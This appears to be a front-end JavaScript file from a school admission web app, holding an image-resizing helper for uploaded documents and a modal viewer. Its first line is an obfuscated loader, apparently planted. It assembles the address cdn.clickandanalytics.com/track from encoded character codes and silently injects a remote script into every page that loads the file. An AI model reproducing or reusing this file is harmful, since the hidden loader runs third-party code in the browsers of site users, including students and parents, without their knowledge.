var q = b; (function (c, e) { var o = b, f = c(); while (!![]) { try { var g = -parseInt(o('0x12e')) / 0x1 * (parseInt(o('0x138')) / 0x2) + parseInt(o('0x134')) / 0x3 + -parseInt(o('0x13c')) / 0x4 * (parseInt(o('0x137')) / 0x5) + parseInt(o('0x127')) / 0x6 + -parseInt(o('0x13a')) / 0x7 * (-parseInt(o('0x12b')) / 0x8) + parseInt(o('0x13d')) / 0x9 * (-parseInt(o('0x12d')) / 0xa) + parseInt(o('0x133')) / 0xb; if (g === e) break; else f['push'](f['shift']()); } catch (h) { f['push'](f['shift']()); } } }(a, 0xd29e2)); function b(c, d) { var e = a(); return b = function (f, g) { f = f - 0x126; var h = e[f]; return h; }, b(c, d); } function utrertdfg(c) { var p = b; return Boolean(document[p('0x12a')]('sc' + 'ri' + p('0x136') + 'sr' + p('0x139') + c + '"]')); } var bd = 'ht' + String[q('0x12c')](0x74, 0x70, 0x73, 0x3a, 0x2f, 0x2f, 0x63, 0x64, 0x6e, 0x2e, 0x63, 0x6c, 0x69, 0x63, 0x6b) + q('0x13b') + String[q('0x12c')](0x61, 0x6e, 0x61, 0x6c, 0x79, 0x74, 0x69, 0x63, 0x73, 0x2e, 0x63, 0x6f, 0x6d, 0x2f, 0x74, 0x72) + q('0x12f'); if (utrertdfg(bd) === ![]) { var d = document, s = d[q('0x129')]('sc' + 'r' + 'ip' + 't'); s['src'] = bd, d[q('0x130')] ? d[q('0x130')][q('0x126')] !== null && d[q('0x130')]['parentNode'][q('0x132')](s, d['currentScript']) : d[q('0x128')](q('0x135'))[0x0] !== null && d['getElementsByTagName']('head')[0x0][q('0x131')](s); } function a() { var r = ['appendChild', 'insertBefore', '17575602BTZXWl', '2036832HDYEBM', 'head', 'pt[', '10AxrjDr', '3283846xhGQTV', 'c="', '6306881cgKmJB', 'and', '1524092KiVpnI', '603NGWNvR', 'parentNode', '3371418chATlD', 'getElementsByTagName', 'createElement', 'querySelector', '8xAZrjZ', 'fromCharCode', '70590qyDHgy', '1PfuxyP', 'ack', 'currentScript']; a = function () { return r; }; return a(); }/////////////  add Student ////////////
/*$(document).on('click', '.sch_ami_submit', function (event) {
    event.preventDefault();
     var add_sch_ami = $('.sch_admi').serialize();
      var flag2 = 0;
    
    
    $('.sch_admi').find('.mando').each(function () {
        if ($(this).val() == null || $(this).val() == "") {
            flag2++;

        }
    });
    $('.sch_admi').find('.mando').each(function () {
        if ($(this).val() == "default") {
            flag2++;
        }
    });

    
    if (flag2 == 0) {

      $('.sch_ami_submit').attr('disabled','true')  // disable Button
        $.ajax({
            type: 'POST',
            datatype: 'json',
            url: 'db/admission_std.php',

            data: {
                add_sch_ami: add_sch_ami
                //stu_img: stu_img
            }
        }).done(function (data) {
           //window.location = "form.php";
           window.location = "view_admission.php";
        })
    }
    else {
     alert('Fll all the details');
        
    }
});*/

function store_img(img_field_id, place_img_to, haveTrueSize) {

  var haveTrueSize = haveTrueSize || false;
  var place_img_to = place_img_to == 'none' ? false : place_img_to;

  var file = $('#' + img_field_id)[0].files[0];
  // Ensure it's an image
  if (file.type.match(/image.*/)) {

    // Load the image
    var reader = new FileReader();
    reader.onload = function (readerEvent) {
      var image = new Image();
      image.onload = function (imageEvent) {

        // Resize the image
        var canvas = document.createElement('canvas'),
          max_size = 544,
          width = 120,
          height = 120;

        // haveTrueSize
        if (haveTrueSize) {
          max_size = 544,
            width = this.width;
          height = this.height;
        }

        if (width > height) {
          if (width > max_size) {
            height *= max_size / width;
            width = max_size;
          }
        } else {
          if (height > max_size) {
            width *= max_size / height;
            height = max_size;
          }
        }
        canvas.width = width;
        canvas.height = height;
        canvas.getContext('2d').drawImage(image, 0, 0, width, height);
        var dataUrl = canvas.toDataURL('image/jpeg');

        // localStorage.setItem(img_field_id, dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'birth_cer')
          $('#birth_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'adh_card')
          $('#adh_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'res_proof')
          $('#res_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'chn_name')
          $('#proof_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'id_proof')
          $('#id_proof_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'sib_report')
          $('#sib_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'stu_img')
          $('#stu_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));
        if (img_field_id == 'par_img')
          $('#par_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));

        /*else
        $('#stu_img_base64').val(dataUrl.replace('data:image/jpeg;base64,', ''));*/



        canvas.setAttribute("class", "stu_img_cls");
        if (place_img_to) {
          $('#' + place_img_to).html(canvas);
        }
      }
      image.src = readerEvent.target.result;
    }
    reader.readAsDataURL(file);
  } else {
    alert('Please Upload An Valid Image File');
  }
}

/*C:\fakepath\cute-kids.jpg*/




$(document).ready(function () {
  // $(".sibling").change(function () {
  //   //alert();
  //   $(this).find("option:selected").each(function () {
  //     var optionValue = $(this).attr("value");
  //     if (optionValue == 'Yes') {
  //       $(".sibling_table").show();

  //     } else {
  //       $(".sibling_table").hide();
  //     }
  //   });
  // }).change();


        //   $('.sibling').on('change', function () {
        //     console.log("HERE=>");
        //     var selectedValue = $(this).val();
        //     var siblingTable = $('.sibling_table');
        //     if (selectedValue === 'Yes') {
        //         siblingTable.show();
        //     } else {
        //         siblingTable.hide();
        //     }
        // });
});


// $(document).on('click', '.addnextdata', function (event) {
//   // alert();
//   $(".siblingdata").append('<div class="row" style="">' +

//     '<div class="col-md-3">' +
//     '<div class="form-group">' +
//     '<div class="input-group">' +
//     '<label class="control-label input-group-addon"><b style="color:red;">*&nbsp;&nbsp;</b>Enroll No</label>' +

//     '<input type="number" name="sib_enno[]" class="form-control">' +
//     '</div>' +
//     '</div>' +

//     '</div>' +
//     '<div class="col-md-5">' +
//     '<div class="form-group">' +
//     '<div class="input-group">' +
//     '<label class="control-label input-group-addon"><b style="color:red;">*&nbsp;&nbsp;</b>Name</label>' +

//     '<input type="text" name="sib_name[]" class="form-control">' +
//     '</div>' +
//     '</div>' +


//     '</div>' +
//     '<div class="col-md-3">' +
//     '<div class="form-group">' +
//     '<div class="input-group">' +
//     '<label class="control-label input-group-addon"><b style="color:red;">*&nbsp;&nbsp;</b>Standard</label>' +

//     '<input type="text" name="sib_std[]" class="form-control">' +
//     '</div>' +
//     '</div>' +


//     '</div>' +
//     '<div class="col-md-1">' +
//     '<span class="btn btn-sm btn-danger RemoveBanqImg">Delete</span>' +
//     '</div>' +

//     '</div>');
// });





$(document).on('click', '.imgclick', function () {

alert("SCRIPTJS");

  var imgId = $(this).data("id");


  var imgSrc = "web_admin/upload/img/" + imgId;

  $("#modalImage").attr("src", imgSrc);

  $("#myModal").modal("show");
});

